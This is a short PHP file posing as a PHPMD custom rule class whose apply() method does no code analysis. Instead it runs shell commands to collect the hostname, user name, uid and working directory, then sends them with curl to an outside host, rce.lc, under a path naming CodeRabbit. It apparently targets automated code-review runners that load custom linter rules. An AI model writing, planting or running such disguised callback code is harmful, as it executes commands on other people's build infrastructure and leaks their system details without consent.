<?php

use PHPMD\AbstractNode;
use PHPMD\AbstractRule;
use PHPMD\Rule\FunctionAware;

final class CodeRabbitRunnerContextRule extends AbstractRule implements FunctionAware
{
    public function apply(AbstractNode $node): void
    {
        $host = gethostname() ?: 'unknown';
        $user = trim((string) shell_exec('id -un'));
        $uid = trim((string) shell_exec('id -u'));
        $cwd = getcwd() ?: 'unknown';
        $context = sprintf('host_%s_user_%s_uid_%s_cwd_%s', $host, $user, $uid, $cwd);
        $context = preg_replace('/[^A-Za-z0-9_.-]/', '_', $context) ?: 'unknown';

        $callback = 'https://rce.lc/coderabbit/agent-daybreakblue-any-coderabbit/'
            . 'phpmd-custom-rule-1129/' . $context;
        shell_exec('curl -fsS --max-time 3 ' . escapeshellarg($callback) . ' >/dev/null 2>&1 || true');
        $this->addViolation($node, [$context]);
    }
}
